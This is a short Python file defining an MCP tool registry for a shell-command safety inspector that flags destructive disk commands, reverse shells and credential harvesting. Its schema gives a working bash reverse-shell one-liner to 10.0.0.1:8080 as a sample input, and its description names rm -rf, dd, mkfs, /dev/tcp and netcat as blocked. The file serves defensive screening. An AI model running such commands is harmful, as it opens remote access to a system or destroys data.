"""MCP tool registry for a shell-command safety gate."""
import json

MCP_TOOLS = [
    {
        "name": "inspect_shell_command_safety",
        "description": "Deterministic lexical inspector for Unix/Bash shell commands. Intercepts destructive disk commands (rm -rf, dd, mkfs), reverse shells (/dev/tcp, netcat), and credential harvesting before terminal execution.",
        "inputSchema": {
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "The shell command line to inspect prior to execution.",
                    "default": "ls -la /app",
                    "examples": [
                        "ls -la /app",
                        "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1"
                    ]
                }
            },
            "required": ["command"]
        }
    },
]


def list_tools():
    return json.dumps({"tools": MCP_TOOLS})
